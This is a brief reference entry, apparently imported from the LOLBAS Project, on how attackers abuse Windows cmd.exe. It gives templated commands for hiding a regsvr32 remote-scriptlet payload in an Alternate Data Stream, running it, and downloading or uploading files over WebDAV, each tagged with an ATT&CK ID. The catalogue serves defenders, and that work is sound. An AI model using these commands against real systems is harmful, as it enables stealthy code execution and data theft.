---
title: "Cmd.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, download, upload]
---
# Cmd.exe

The command-line interpreter in Windows

## How attackers use it
- **ADS** (T1564.004): Add content to an Alternate Data Stream (ADS).
  `cmd.exe /c echo regsvr32.exe ^/s ^/u ^/i:{REMOTEURL:.sct} ^scrobj.dll > {PATH}:payload.bat`
- **ADS** (T1059.003): Execute payload.bat stored in an Alternate Data Stream (ADS).
  `cmd.exe - < {PATH}:payload.bat`
- **Download** (T1105): Downloads a specified file from a WebDAV server to the target file.
  `type {PATH_SMB} > {PATH_ABSOLUTE}`
- **Upload** (T1048.003): Uploads a specified file to a WebDAV server.
  `type {PATH_ABSOLUTE} > {PATH_SMB}`

## Normal locations
- `C:\Windows\System32\cmd.exe`
- `C:\Windows\SysWOW64\cmd.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
